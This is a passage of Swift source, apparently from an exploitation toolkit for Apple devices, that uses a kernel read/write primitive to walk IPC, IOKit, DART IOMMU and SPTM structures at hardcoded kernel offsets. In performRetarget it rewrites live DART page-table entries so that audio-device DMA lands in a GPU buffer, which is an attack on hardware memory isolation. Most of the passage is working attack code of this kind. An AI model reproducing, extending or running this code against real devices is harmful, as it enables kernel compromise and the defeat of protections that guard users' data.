                    guard pa != 0 else { continue }
                    if let va = pa2va(pa, ranges) {
                        emit(String(format: "PA2VA %@ i%u%@ pa=0x%llx va=0x%llx",
                                    label, i, tag, pa, va))
                        safeWords(va, 0x20, label: "FWIMG \(label) i\(i)\(tag)")
                        for off in [UInt64(0x1b46d), 0x1c000] {
                            self.probeFirmwareAt(va &+ off,
                                label: "\(label) i\(i)\(tag)+0x\(String(off, radix: 16))")
                        }
                    } else {
                        emit(String(format: "PA2VA %@ i%u%@ pa=0x%llx no aperture range",
                                    label, i, tag, pa))
                    }
                }
                emit(String(format: "SEG %@ i%u seg_raw=0x%llx seg=0x%llx +18=0x%llx +20=0x%llx iop=0x%llx size=0x%llx",
                            label, i, segRaw, seg, ap18, ap20, iop, size))
                let iopSane = (iop < 0x2000_0000) ||
                    (iop >= 0x1_0000_0000 && iop < 0x1_2000_0000)
                let sizeSane = size > 0 && size <= 0x200_0000
                if !iopSane || !sizeSane {
                    emit("SEG \(label) i\(i): implausible iop/size, skipped")
                    i += 1
                    continue
                }
                // Segment +0x38 is a per-segment heap object (candidate
                // IOMemoryMap). Dump it and, if its +0x30 is a RAM pointer,
                // test the signature there. This is the AP-side view.
                let aux = ds_kreadptr(seg &+ 0x38)
                if aux != 0, ds_isvalid(aux), zoneVA(aux) || kernelStatic(aux) {
                    safeWords(aux, 0xe8, label: "SEGAUX \(label) i\(i)")
                    let fa = ds_kreadptr(aux &+ 0x30)
                    let fl = ds_kread64(aux &+ 0x38)
                    let fa28 = ds_kreadptr(aux &+ 0x28)
                    emit(String(format: "SEGAUX %@ i%u aux=0x%llx +0x28=0x%llx +0x30=0x%llx +0x38=0x%llx",
                                label, i, aux, fa28, fa, fl))
                    // Try both candidate field pairs for (fAddress, fLength).
                    for (base, tag) in [(fa, "30/38"), (fa28, "28/30")] {
                        if base != 0, ds_isvalid(base), zoneVA(base) || kernelStatic(base) {
                            probeFirmwareAt(base &+ 0x1b46d,
                                            label: "\(label) i\(i)aux\(tag)")
                            probeFirmwareAt(base &+ 0x1c000,
                                            label: "\(label) i\(i)aux\(tag)c000")
                        }
                    }
                    _ = fl
                } else {
                    emit(String(format: "SEGAUX %@ i%u aux=0x%llx not RAM, refused",
                                label, i, aux))
                }

                for (ap, an) in [(ap18, "18"), (ap20, "20")] {                    guard ap != 0, ds_isvalid(ap),
                          zoneVA(ap) || kernelStatic(ap) else {
                        emit("SEG \(label) i\(i)ap\(an): AP not RAM, refused")
                        continue
                    }
                    // Firmware IOP space is 0x100000000 + image offset; the
                    // segment stores the image-offset base (0, 0x1c000).
                    let sigVA: UInt64 = 0x1b46d
                    let iopVA = iop >= 0x1_0000_0000 ? iop : 0x1_0000_0000 &+ iop
                    let target = 0x1_0000_0000 &+ sigVA
                    if iopVA <= target, target < iopVA &+ size {
                        probeFirmwareAt(ap &+ (target &- iopVA),
                                        label: "\(label) i\(i)ap\(an)iop")
                    }
                    if sigVA >= iop, sigVA < iop &+ size {
                        probeFirmwareAt(ap &+ (sigVA &- iop),
                                        label: "\(label) i\(i)ap\(an)rel")
                    }
                    // Also test the raw descriptor base (segments-only load).
                    probeFirmwareAt(ap &+ 0x1b46d,
                                    label: "\(label) i\(i)ap\(an)base")
                }
            } else {
                emit(String(format: "SEG %@ i%u seg_raw=0x%llx seg=0x%llx not RAM, refused",
                            label, i, segRaw, seg))
            }
            i += 1
        }
    }

    /// RTBuddyFirmware+0x28 is the fallback map array (IOMemoryMap per
    /// segment). Map: +0x28 fOffset, +0x30 fAddress (kernel VA), +0x38
    /// fLength. Walk it only within RAM and probe the signature at
    /// fAddress + (0x1b46d - fOffset).
    private func firmwareMaps(_ fw: UInt64, label: String) {
        let arrRaw = ds_kread64(fw &+ 0x28)
        let arr = ds_kreadptr(fw &+ 0x28)
        emit(String(format: "FMAP %@ fw+0x28_raw=0x%llx arr=0x%llx", label, arrRaw, arr))
        guard arr != 0, ds_isvalid(arr), zoneVA(arr) || kernelStatic(arr) else {
            emit("FMAP \(label): map array not RAM, refused")
            return
        }
        safeWords(arr, 0x40, label: "FMAP \(label) arr")
        let c = safeKread32(arr &+ 0x14) ?? 0
        let eRaw = ds_kread64(arr &+ 0x20)
        let elems = ds_kreadptr(arr &+ 0x20)
        emit(String(format: "FMAP %@ count=0x%x elems_raw=0x%llx elems=0x%llx",
                    label, c, eRaw, elems))
        guard c > 0, c <= 16, elems != 0, ds_isvalid(elems),
              zoneVA(elems) || kernelStatic(elems) else { return }
        var i = 0
        while i < Int(c), i < 4 {
            let map = ds_kreadptr(elems &+ UInt64(i) &* 8)
            if map != 0, ds_isvalid(map), zoneVA(map) || kernelStatic(map) {
                safeWords(map, 0x40, label: "FMAP \(label) m\(i)")
                let off = ds_kread64(map &+ 0x28)
                let fa = ds_kreadptr(map &+ 0x30)
                let fl = ds_kread64(map &+ 0x38)
                emit(String(format: "FMAP %@ m%d map=0x%llx off=0x%llx fa=0x%llx len=0x%llx",
                            label, i, map, off, fa, fl))
                if fa != 0, ds_isvalid(fa), zoneVA(fa) || kernelStatic(fa) {
                    if 0x1b46d >= off, 0x1b46d < off &+ fl {
                        probeFirmwareAt(fa &+ (0x1b46d &- off),
                                        label: "\(label) map\(i)delta")
                    }
                    probeFirmwareAt(fa &+ 0x1b46d,
                                    label: "\(label) map\(i)base")
                }
            } else {
                emit(String(format: "FMAP %@ m%d map=0x%llx not RAM, refused",
                            label, i, map))
            }
            i += 1
        }
    }

    private func firmwareArray(_ fw: UInt64, label: String) {
        guard fw != 0, ds_isvalid(fw), plausibleHeapVA(fw) else { return }
        let arrRaw = ds_kread64(fw &+ 0xa0)
        let arr = ds_kreadptr(fw &+ 0xa0)
        emit(String(format: "FWA %@ fw=0x%llx +0xa0_raw=0x%llx arr=0x%llx",
                    label, fw, arrRaw, arr))
        guard arr != 0, ds_isvalid(arr),
              zoneVA(arr) || kernelStatic(arr) else {
            emit("FWA \(label): arr is not a RAM pointer, refused")
            return
        }
        // OSArray header observed on this build (fw+0xa0):
        //   +0x00 vptr, +0x08 retain/flags, +0x14 count,
        //   +0x20 element-array pointer (PAC'd)  <- not +0x28 (that is the
        //   array's own vtable/meta word and produced the bogus SEG lines).
        safeWords(arr, 0x40, label: "FWA \(label) arr")
        for (co, eo) in [(UInt64(0x14), UInt64(0x20)),
                         (0x10, 0x20), (0x14, 0x28), (0x38, 0x30)] {
            let c = safeKread32(arr &+ co) ?? 0
            let eRaw = ds_kread64(arr &+ eo)
            let e = ds_kreadptr(arr &+ eo)
            emit(String(format: "FWA %@ count@0x%llx=%u elems@0x%llx_raw=0x%llx elems=0x%llx",
                        label, co, c, eo, eRaw, e))
            if c > 0, c <= 64, e != 0, ds_isvalid(e), (e & 7) == 0,
               zoneVA(e) || kernelStatic(e) {
                probeSegmentArray(e, count: c, label: label)
                return
            }
        }
    }

    /// Focused firmware read: RTBuddy(SIO) node -> +0x21e0 -> segment table ->
    /// physical address -> kernel linear map (`phystokv`) -> bytes compared
    /// with the actual firmware file. Prints ~12 lines, nothing else.
    /// Focused DART test: validate the AppleT8110DART object, read the
    /// instance array, then a single no-op PTE write (same value) with
    /// read-back. If the tables are EL1-writable the DART route is alive;
    /// if it faults or reverts, SPTM owns them. Pre-write lines are fsynced.
    private var dartWalkBudget = 0
    private var dartWalkLeaves = 0
    private var dartWalkInternal = 0
    private var dartWalkLeavesAP = 0
    private var dartWalkAPBase: UInt64 = 0
    private var dartDumpAP = false
    private var dartGVirt: UInt64 = 0
    private var dartGPhys: UInt64 = 0
    private var dartGSize: UInt64 = 0
    private var dartLastRunPa: UInt64 = 0
    private var dartRunDumps = 0
    private var dartFwLeaves = 0
    private var dartSamples: [(ea: UInt64, e: UInt64, pa: UInt64, va: UInt64, words: [UInt64])] = []
    private var dartChanged: [(ea: UInt64, e: UInt64, pa: UInt64)] = []
    private var dartRetarget = false
    private var dartRetargetPA: UInt64 = 0
    private var metalBuf: MTLBuffer?
    private let metalMarker: UInt32 = 0x4d45_5441

    /// Focused DART map walk: per-SID root -> L1 -> L2 -> L3 leaves, using the
    /// allocator's own index shifts (33,22,11,0) and the kernel aperture table
    /// for table PA -> VA. Prints a bounded tree and leaf PAs. Read-only.
    private func focusedDARTWalk(_ dumpAP: Bool = false) {
        emit("DARTW: start")
        guard laramgr.shared.dsready else { emit("DARTW: KRW not ready"); return }
        parkKRW()
        guard loadIOKit() else { emit("DARTW: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let task = ds_get_our_task()
        guard ds_isvalid(task), plausibleHeapVA(task) else {
            emit("DARTW: bad task")
            return
        }
        let space = ds_kreadptr(task &+ IPC.taskItkSpace)
        guard space != 0, ds_isvalid(space), plausibleHeapVA(space),
              let table = ipcTable(space: space) else {
            emit("DARTW: no ipc space/table")
            return
        }
        var held: [UInt32] = []
        defer {
            for h in held { _ = ioObjectRelease?(h) }
            parkKRW()
        }
        let d = resolveMatched("AppleT8110DART", pathNeedle: "dart-sio",
                               table: table, label: "DART", held: &held)
        guard let obj = validateNode(d.node, port: d.port, label: "DART") else {
            emit("DARTW: node rejected")
            return
        }
        let vp = ds_kreadptr(obj)
        let expected = 0xffff_fff0_07d6_2c18 &+ slide
        guard vp == expected else {
            emit("DARTW: identity mismatch")
            return
        }
        let alloc = ds_kreadptr(obj &+ 0xc50)
        guard alloc != 0, ds_isvalid(alloc),
              zoneVA(alloc) || kernelStatic(alloc) else {
            emit("DARTW: no allocator")
            return
        }
        let ranges = uatRanges()
        let gVb = safeKread(0xffff_fff0_07a7_8c68 &+ slide) ?? 0
        let gPb = safeKread(0xffff_fff0_07aa_99f0 &+ slide) ?? 0
        let gPs = safeKread(0xffff_fff0_07aa_99f8 &+ slide) ?? 0
        dartWalkAPBase = gPb
        dartDumpAP = dumpAP
        dartGVirt = gVb
        dartGPhys = gPb
        dartGSize = gPs
        dartLastRunPa = 0
        dartRunDumps = 0
        dartFwLeaves = 0
        emit(String(format: "DARTW: gPhysBase=0x%llx gPhysSize=0x%llx gVirtBase=0x%llx",
                    gPb, gPs, gVb))
        dartWalkBudget = 300000
        dartWalkLeaves = 0
        dartWalkInternal = 0
        dartWalkLeavesAP = 0
        dartSamples.removeAll()
        dartChanged.removeAll()
        var sid = 0
        while sid < 3 {
            let st = ds_kreadptr(alloc &+ 0x1e0 &+ UInt64(sid) &* 8)
            if st != 0, ds_isvalid(st), zoneVA(st) || kernelStatic(st) {
                emit(String(format: "DARTW: sid%d state=0x%llx", sid, st))
                walkDartTable(st, level: 0, sid: sid, path: 0, ranges: ranges)
            } else {
                emit(String(format: "DARTW: sid%d no state", sid))
            }
            sid += 1
        }
        emit("DARTW: done budget=\(dartWalkBudget) leaves=\(dartWalkLeaves) sampled=\(dartSamples.count)")
        if dumpAP { sampleDartActivity() }
        if dartRetarget { performRetarget() }
    }

    /// Allocate a shared Metal buffer, touch it on the GPU, and resolve its PA
    /// by walking the UAT contexts. The PA is accepted only if the page's
    /// first qword equals the buffer marker through the aperture table.
    private func setupMetalRetarget() -> Bool {
        guard let dev = MTLCreateSystemDefaultDevice(),
              let queue = dev.makeCommandQueue() else {
            emit("RETGT: no Metal device/queue")
            return false
        }
        guard let lib = try? dev.makeLibrary(URL: URL(fileURLWithPath: metallibPath())),
              let fn = lib.makeFunction(name: "agxuat_touch"),
              let pso = try? dev.makeComputePipelineState(function: fn) else {
            emit("RETGT: no agxuat_touch pipeline")
            return false
        }
        guard let buf = makeBuffer(dev: dev, marker: metalMarker),
              touch(buf, value: metalMarker, queue: queue, pso: pso) else {
            emit("RETGT: buffer/touch failed")
            return false
        }
        metalBuf = buf
        let va = buf.gpuAddress
        let markerQ = UInt64(metalMarker) | (UInt64(metalMarker) << 32)
        guard let pa = resolveMetalPA(va: va, markerQ: markerQ) else {
            emit(String(format: "RETGT: could not resolve PA for va=0x%llx", va))
            return false
        }
        dartRetargetPA = pa
        dartRetarget = true
        emit(String(format: "RETGT: buffer va=0x%llx pa=0x%llx", va, pa))
        return true
    }

    private func resolveMetalPA(va: UInt64, markerQ: UInt64) -> UInt64? {
        let slide = ds_get_kernel_slide()
        let ranges = uatRanges()
        let tb = safeKread(K.uatRegionGlobals &+ slide &+ 0x10) ?? 0
        guard tb != 0, ds_isvalid(tb) else {
            emit("RETGT: no TTBAT")
            return nil
        }
        let pc = (va >> 36) & 7
        let pd = (va >> 25) & 0x7ff
        let pt = (va >> 14) & 0x7ff
        var ctx = 0
        while ctx < 64 {
            let t0 = safeKread(tb &+ UInt64(ctx * 16)) ?? 0
            if t0 != 0, (t0 & 1) != 0 {
                let base0 = t0 & 0x0000_ffff_ffff_fffe
                if let l1 = pa2va(base0, ranges) {
                    let l1e = safeKread(l1 &+ pc &* 8) ?? 0
                    if (l1e & 1) != 0 {
                        let pa1 = l1e & 0x0000_ffff_ffff_c000
                        if let l2 = pa2va(pa1, ranges) {
                            let l2e = safeKread(l2 &+ pd &* 8) ?? 0
                            if (l2e & 1) != 0 {
                                let pa2 = l2e & 0x0000_ffff_ffff_c000
                                if let l3 = pa2va(pa2, ranges) {
                                    let pte = safeKread(l3 &+ pt &* 8) ?? 0
                                    if (pte & 1) != 0 {
                                        let pa = pte & 0x0000_ffff_ffff_c000
                                        if let pav = pa2va(pa, ranges),
                                           (safeKread(pav) ?? 0) == markerQ {
                                            emit(String(format: "RETGT: ctx%d verified va=0x%llx pa=0x%llx",
                                                        ctx, va, pa))
                                            return pa
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
            ctx += 1
        }
        emit("RETGT: marker not found in any UAT context")
        return nil
    }

    /// Retarget each live audio leaf, in turn, at the Metal buffer's PA. Stop
    /// at the first leaf that makes DMA-written samples appear in the buffer.
    /// Every modified entry is restored before moving on.
    private func performRetarget() {
        guard let buf = metalBuf, dartRetargetPA != 0 else {
            emit("RETGT: not armed")
            return
        }
        guard !dartChanged.isEmpty else {
            emit("RETGT: no live leaf found (nothing changed)")
            return
        }
        let mask: UInt64 = 0x3F_FFFF_FC00
        let markerQ = UInt64(metalMarker) | (UInt64(metalMarker) << 32)
        var tried = Set<UInt64>()
        for ch in dartChanged {
            if tried.contains(ch.ea) { continue }
            tried.insert(ch.ea)
            let newE = (ch.e & ~mask) | ((dartRetargetPA >> 4) & mask)
            emit(String(format: "RETGT: leaf ea=0x%llx pa=0x%llx entry 0x%llx -> 0x%llx (dstPA=0x%llx)",
                        ch.ea, ch.pa, ch.e, newE, dartRetargetPA))
            ds_kwrite64(ch.ea, newE)
            Thread.sleep(forTimeInterval: 1.0)
            let words = buf.contents().bindMemory(to: UInt64.self,
                                                  capacity: Int(K.pageSize) / 8)
            var changed = 0
            var first: UInt64 = 0
            var i = 0
            while i < Int(K.pageSize) / 8 {
                if words[i] != markerQ {
                    if changed == 0 { first = words[i] }
                    changed += 1
                }
                i += 1
            }
            emit(String(format: "RETGT: after 1s dst changed=%d/%d first=0x%llx",
                        changed, Int(K.pageSize) / 8, first))
            ds_kwrite64(ch.ea, ch.e)
            emit("RETGT: restored original entry")
            if changed != 0 {
                emit(String(format: "RETGT: DMA WRITE CONFIRMED via ea=0x%llx pa=0x%llx",
                            ch.ea, ch.pa))
                return
            }
        }
        emit("RETGT: no DMA writes observed on any live leaf")
    }

    private func readWords(_ va: UInt64, _ n: Int) -> [UInt64]? {
        var out: [UInt64] = []
        var i = 0
        while i < n {
            guard let q = safeKread(va &+ UInt64(i * 8)) else { return nil }
            out.append(q)
            i += 1
        }
        return out
    }

    /// Three reads of each sampled AP leaf, 200 ms apart. A page that changes
    /// while the device is otherwise idle is one the SIO DMA is actively
    /// writing — the retarget candidate.
    private func sampleDartActivity() {
        guard !dartSamples.isEmpty else { emit("DARTLIVE: no samples"); return }
        emit("DARTLIVE: sampling \(dartSamples.count) leaves")
        var round = 0
        while round < 3 {
            round += 1
            Thread.sleep(forTimeInterval: 0.2)
            var changed = 0
            var i = 0
            while i < dartSamples.count {
                if let w = readWords(dartSamples[i].va, 8) {
                    let old = dartSamples[i].words
                    if w != old {
                        var d = 0
                        while d < 8, w[d] == old[d] { d += 1 }
                        emit(String(format: "DARTLIVE: r%d pa=0x%llx va=0x%llx q%d 0x%llx -> 0x%llx",
                                    round, dartSamples[i].pa, dartSamples[i].va, d,
                                    old[min(d, 7)], w[min(d, 7)]))
                        if dartChanged.count < 8 {
                            dartChanged.append((dartSamples[i].ea,
                                                dartSamples[i].e,
                                                dartSamples[i].pa))
                        }
                        dartSamples[i].words = w
                        changed += 1
                    }
                }
                i += 1
            }
            emit("DARTLIVE: r\(round) changed=\(changed)")
        }
    }

    private func walkDartTable(_ table: UInt64, level: Int, sid: Int,
                               path: UInt64, ranges: [PhysRange]) {
        let n = level == 0 ? 64 : (level == 1 ? 512 : 2048)
        let shift = [UInt64(33), 22, 11, 0][level]
        var idx = 0
        while idx < n {
            if dartWalkBudget <= 0 { return }
            dartWalkBudget -= 1
            let ea = table &+ UInt64(idx) &* 8
            guard let e = safeKread(ea) else { return }
            if e == 0 || (e & 1) == 0 { idx += 1; continue }
            let pa = (e & 0x3F_FFFF_FC00) << 4
            let np = path | (UInt64(idx) << shift)
            if level >= 3 {
                let pa0 = (e & 0x3F_FFFF_FC00) << 4
                if pa0 >= 0x100_019f_c000, pa0 < 0x100_0258_4000,
                   dartFwLeaves < 160 {
                    emit(String(format: "DARTW: FWLEAF sid%d iova=0x%llx entry=0x%llx pa=0x%llx",
                                sid, np, e, pa0))
                    dartFwLeaves += 1
                }
                let isAP = dartWalkAPBase != 0 && pa >= dartWalkAPBase
                if isAP {
                    var mapped: UInt64? = nil
                    if dartDumpAP, let v = pa2va(pa, ranges) {
                        mapped = v
                        if dartSamples.count < 4096, let w = readWords(v, 8) {
                            dartSamples.append((ea, e, pa, v, w))
                        }
                        if pa != dartLastRunPa &+ 0x4000, dartRunDumps < 12 {
                            safeWords(v, 0x40, label: "DARTB sid\(sid) pa=0x\(String(pa, radix: 16))")
                            dartRunDumps += 1
                        }
                        dartLastRunPa = pa
                    }
                    if dartWalkLeavesAP < 64 {
                        var line = String(format: "DARTW: sid%d LEAF-AP iova=0x%llx entry=0x%llx pa=0x%llx",
                                          sid, np, e, pa)
                        if dartDumpAP {
                            if let v = mapped {
                                line += String(format: " va=0x%llx", v)
                            } else {
                                line += " va=none"
                            }
                        }
                        emit(line)
                    }
                    dartWalkLeavesAP += 1
                    dartWalkLeaves += 1
                } else if !isAP, dartWalkLeaves < 32 {
                    emit(String(format: "DARTW: sid%d LEAF iova=0x%llx entry=0x%llx pa=0x%llx low-RAM",
                                sid, np, e, pa))
                    dartWalkLeaves += 1
                }
            } else if let va = pa2va(pa, ranges) {
                if dartWalkInternal < 80 {
                    emit(String(format: "DARTW: sid%d L%d idx=%d entry=0x%llx pa=0x%llx va=0x%llx",
                                sid, level, idx, e, pa, va))
                    dartWalkInternal += 1
                }
                walkDartTable(va, level: level + 1, sid: sid, path: np, ranges: ranges)
            } else if dartWalkInternal < 80 {
                emit(String(format: "DARTW: sid%d L%d idx=%d pa=0x%llx no-va",
                            sid, level, idx, pa))
                dartWalkInternal += 1
            }
            idx += 1
        }
    }

    /// Translate an SPTM linear-map VA into the kernel's linear-map alias of
    /// the same physical page. SPTM and XNU both take virtBase/physBase from
    /// boot_args; if they match this returns the same VA. Never guesses: the
    /// address must be inside both linear ranges.
    private func sptmKernelAlias(_ sptmVirt: UInt64,
                                 sVirt: UInt64, sPhys: UInt64, sSize: UInt64,
                                 kVirt: UInt64, kPhys: UInt64, kSize: UInt64) -> UInt64? {
        guard sptmVirt >= 0xffff_0000_0000_0000, (sptmVirt & 7) == 0 else { return nil }
        guard sVirt != 0, sSize >= 0x4000, sptmVirt >= sVirt,
              sptmVirt &- sVirt < sSize else { return nil }
        let pa = sPhys &+ (sptmVirt &- sVirt)
        guard kPhys != 0, kSize >= 0x4000, pa >= kPhys,
              pa &- kPhys < kSize else { return nil }
        return kVirt &+ (pa &- kPhys)
    }

    private func dumpSptmWords(_ addr: UInt64, count: Int, label: String) {
        var idx = 0
        while idx < count {
            let start = idx
            var line = ""
            var j = 0
            while j < 4 && idx < count {
                let v = ds_kread64(addr &+ UInt64(idx) * 8)
                line += String(format: "%016llx ", v)
                idx += 1
                j += 1
            }
            emit("SPTM: " + label + String(format: "+0x%03llx: ", UInt64(start) * 8) +
                 line.trimmingCharacters(in: .whitespaces))
        }
    }

    private func sptmCString(_ sptmVirt: UInt64,
                             sVirt: UInt64, sPhys: UInt64, sSize: UInt64,
                             kVirt: UInt64, kPhys: UInt64, kSize: UInt64,
                             maxLen: Int) -> String? {
        guard let a = sptmKernelAlias(sptmVirt, sVirt: sVirt, sPhys: sPhys, sSize: sSize,
                                      kVirt: kVirt, kPhys: kPhys, kSize: kSize) else { return nil }
        var bytes: [UInt8] = []
        var off = 0
        while off < maxLen {
            let q = ds_kread64(a &+ UInt64(off))
            var i = 0
            while i < 8 && bytes.count < maxLen {
                let b = UInt8(truncatingIfNeeded: q >> UInt64(i * 8))
                if b == 0 { return String(bytes: bytes, encoding: .ascii) }
                if b < 0x20 || b > 0x7e { return nil }
                bytes.append(b)
                i += 1
            }
            off += 8
        }
        return String(bytes: bytes, encoding: .ascii)
    }

    /// B92 read-only SPTM object/global probe. Uses the corrected live UAT
    /// global pointer slot at image offset +0x80dd0, then validates and follows
    /// SPTM linear-map pointers only when they resolve inside both SPTM's and
    /// XNU's physmap ranges. No writes; park after every read.
    private func focusedSptmRead(kernbase: UInt64) {
        emit("SPTM: start (B92 corrected G)")
        guard laramgr.shared.dsready else { emit("SPTM: KRW not ready"); return }
        parkKRW()
        guard kernbase != 0 else { emit("SPTM: zero kernbase"); return }
        let sptm = kernbase &- 0x2000_0000
        emit(String(format: "SPTM: kernbase=0x%llx base=0x%llx", kernbase, sptm))
        guard ds_isvalid(sptm), (sptm & 7) == 0 else {
            emit("SPTM: base invalid/unmapped guard")
            return
        }
        let magic = ds_kread64(sptm)
        emit(String(format: "SPTM: q0=0x%016llx", magic))
        guard (magic & 0xffff_ffff) == 0xfeed_facf else {
            emit("SPTM: Mach-O magic mismatch")
            emit("SPTM: done")
            return
        }

        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        let bootVirt = ds_kread64(sptm &+ SPTM.offBootVirt)
        let bootPhys = ds_kread64(sptm &+ SPTM.offBootPhys)
        let bootSize = ds_kread64(sptm &+ SPTM.offBootSize)
        let sVirt = ds_kread64(sptm &+ SPTM.offVirtCopy)
        let sPhys = ds_kread64(sptm &+ SPTM.offPhysCopy)
        let sPhysEnd = ds_kread64(sptm &+ SPTM.offPhysEnd)
        let sPages = ds_kread64(sptm &+ SPTM.offMemPages) & 0xffff_ffff
        let stage = ds_kread64(sptm &+ SPTM.offStage)
        let kGVirt = safeKread(0xffff_fff0_07a7_8c68 &+ slide) ?? 0
        let kGPhys = safeKread(0xffff_fff0_07aa_99f0 &+ slide) ?? 0
        let kGSize = safeKread(0xffff_fff0_07aa_99f8 &+ slide) ?? 0

        emit(String(format: "SPTM: boot virt=0x%llx phys=0x%llx size=0x%llx",
                    bootVirt, bootPhys, bootSize))
        emit(String(format: "SPTM: copy virt=0x%llx phys=0x%llx end=0x%llx pages=0x%llx",
                    sVirt, sPhys, sPhysEnd, sPages))
        emit(String(format: "SPTM: kernel linear virt=0x%llx phys=0x%llx size=0x%llx",
                    kGVirt, kGPhys, kGSize))
        emit(String(format: "SPTM: stage=0x%llx", stage))

        guard bootVirt != 0, (bootVirt & 0x3fff) == 0, (bootPhys & 0x3fff) == 0,
              bootSize > 0x1000_0000, bootSize < 0x10_0000_0000,
              kGVirt != 0, kGPhys != 0, kGSize > 0x1000_0000 else {
            emit("SPTM: implausible linear bases; skip deref")
            emit("SPTM: done")
            return
        }
        if sVirt != bootVirt || sPhys != bootPhys {
            emit("SPTM: note copy differs from boot_args")
        }
        let vBase = sVirt != 0 ? sVirt : bootVirt
        let pBase = sPhys != 0 ? sPhys : bootPhys
        let pEnd = sPhysEnd > pBase ? sPhysEnd : bootPhys &+ bootSize
        let linSize = pEnd > pBase ? pEnd &- pBase : bootSize

        let gSlot = ds_kread64(sptm &+ SPTM.offGSlot)
        emit(String(format: "SPTM: G_slot@+0x%llx=0x%016llx", SPTM.offGSlot, gSlot))
        guard let gA = sptmKernelAlias(gSlot, sVirt: vBase, sPhys: pBase, sSize: linSize,
                                       kVirt: kGVirt, kPhys: kGPhys, kSize: kGSize) else {
            emit("SPTM: G pointer not in SPTM/kernel linear range; skip")
            emit("SPTM: done")
            return
        }
        emit(String(format: "SPTM: G sptm_va=0x%llx kernel_va=0x%llx", gSlot, gA))
        dumpSptmWords(gA, count: 0x20, label: "G")

        let gMode = ds_kread64(gA &+ 0x10)
        let gDefState = ds_kread64(gA &+ 0x18)
        let gGuard = ds_kread64(gA &+ 0x60)
        let gTtbatPa = ds_kread64(gA &+ 0x68)
        let gTtbatPages = ds_kread64(gA &+ 0x70)
        let gCtxSp = ds_kread64(gA &+ 0x78)
        let gSharedL2 = ds_kread64(gA &+ 0x80)
        let gSharedL2Pages = ds_kread64(gA &+ 0x88)
        let gShared = ds_kread64(gA &+ 0x90)
        let gSharedPages = ds_kread64(gA &+ 0x98)
        let gHandoff = ds_kread64(gA &+ 0xa0)
        let gHandoffPages = ds_kread64(gA &+ 0xa8)
        let gStateTableSp = ds_kread64(gA &+ 0xb0)
        let gEnforce = ds_kread64(gA &+ 0xd8)
        let gSegLimit = ds_kread64(gA &+ 0xe8)
        let gMapLimit = ds_kread64(gA &+ 0xf0)
        let gStride = ds_kread64(gA &+ 0xf8)

        emit(String(format: "SPTM: G mode=0x%llx defstate=0x%llx guard=0x%llx",
                    gMode, gDefState, gGuard))
        emit(String(format: "SPTM: G ttbat_pa=0x%llx ttbat_pages=0x%llx ctx_table=0x%llx",
                    gTtbatPa, gTtbatPages, gCtxSp))
        emit(String(format: "SPTM: G shared_l2=0x%llx/%llu shared=0x%llx/%llu handoff=0x%llx/%llu",
                    gSharedL2, gSharedL2Pages, gShared, gSharedPages, gHandoff, gHandoffPages))
        emit(String(format: "SPTM: G state_table=0x%llx", gStateTableSp))
        emit(String(format: "SPTM: G enforce=0x%llx seg_limit=0x%llx map_limit=0x%llx stride=0x%llx",
                    gEnforce & 0xff, gSegLimit, gMapLimit, gStride))

        if let a = sptmKernelAlias(gDefState, sVirt: vBase, sPhys: pBase, sSize: linSize,
                                   kVirt: kGVirt, kPhys: kGPhys, kSize: kGSize) {
            emit(String(format: "SPTM: DEFSTATE s=0x%llx k=0x%llx", gDefState, a))
            dumpSptmWords(a, count: 4, label: "DEFSTATE")
            let w = ds_kread64(a)
            let q18 = ds_kread64(a &+ 0x18)
            emit(String(format: "SPTM: DEFSTATE type=0x%llx ctx=0x%llx life=0x%llx q18=0x%016llx",
                        w & 0xff, q18 & 0xffff, (q18 >> 16) & 0xff, q18))
        } else {
            emit("SPTM: DEFSTATE pointer not in linear range")
        }

        if gTtbatPages > 0,
           let ctxA = sptmKernelAlias(gCtxSp, sVirt: vBase, sPhys: pBase, sSize: linSize,
                                      kVirt: kGVirt, kPhys: kGPhys, kSize: kGSize) {
            emit(String(format: "SPTM: CTX table s=0x%llx k=0x%llx pages=0x%llx",
                        gCtxSp, ctxA, gTtbatPages))
            var active: UInt64 = 0
            var i: UInt64 = 0
            while i < 64 {
                let a = ctxA &+ i &* 0x10
                let d0 = ds_kread64(a)
                let d1 = ds_kread64(a &+ 8)
                if d0 != 0 || d1 != 0 {
                    let v0 = d0 & 1
                    let v1 = d1 & 1
                    if v0 != 0 || v1 != 0 { active += 1 }
                    emit(String(format: "SPTM: CTX[%02llu] d0=0x%016llx d1=0x%016llx v=%llu/%llu asid=0x%04llx/0x%04llx b0=0x%llx b1=0x%llx",
                                i, d0, d1, v0, v1,
                                (d0 >> 48) & 0xffff, (d1 >> 48) & 0xffff,
                                d0 & 0x0000_ffff_ffff_fffe, d1 & 0x0000_ffff_ffff_fffe))
                }
                i += 1
            }
            emit("SPTM: CTX scanned=64 valid_entries=\(active)")
        } else {
            emit("SPTM: CTX table unavailable (bad pages/pointer)")
        }

        if gHandoffPages > 0,
           let stA = sptmKernelAlias(gStateTableSp, sVirt: vBase, sPhys: pBase, sSize: linSize,
                                     kVirt: kGVirt, kPhys: kGPhys, kSize: kGSize) {
            emit(String(format: "SPTM: ST table s=0x%llx k=0x%llx pages=0x%llx",
                        gStateTableSp, stA, gHandoffPages))
            dumpSptmWords(stA, count: 4, label: "ST_HDR")
            var nz: UInt64 = 0
            var i: UInt64 = 0
            while i < 65 {
                let a = stA &+ 0x20 &+ i &* 0x18
                let w = ds_kread64(a)
                let q8 = ds_kread64(a &+ 8)
                let q10 = ds_kread64(a &+ 0x10)
                if w != 0 || q8 != 0 || q10 != 0 {
                    nz += 1
                    if nz <= 80 {
                        emit(String(format: "SPTM: ST[%02llu] w=0x%llx q8=0x%016llx q10=0x%016llx",
                                    i, w & 0xffff_ffff, q8, q10))
                    }
                }
                i += 1
            }
            let tail638 = ds_kread64(stA &+ 0x638)
            let tail640 = ds_kread64(stA &+ 0x640)
            emit(String(format: "SPTM: ST nonzero=%llu tail638=0x%016llx tail640=0x%016llx",
                        nz, tail638, tail640))
        } else {
            emit("SPTM: ST table unavailable (bad pages/pointer)")
        }

        let paptCount = ds_kread64(sptm &+ SPTM.offPaptCount) & 0xffff_ffff
        emit(String(format: "SPTM: PAPT count=%llu", paptCount))
        if paptCount > 0 && paptCount <= SPTM.paptMax {
            var i: UInt64 = 0
            while i < paptCount {
                let a = sptm &+ SPTM.offPaptEntries &+ (i &* SPTM.paptStride)
                let nameSp = ds_kread64(a)
                let typ = ds_kread64(a &+ 8) & 0xff
                let start = ds_kread64(a &+ 0x10)
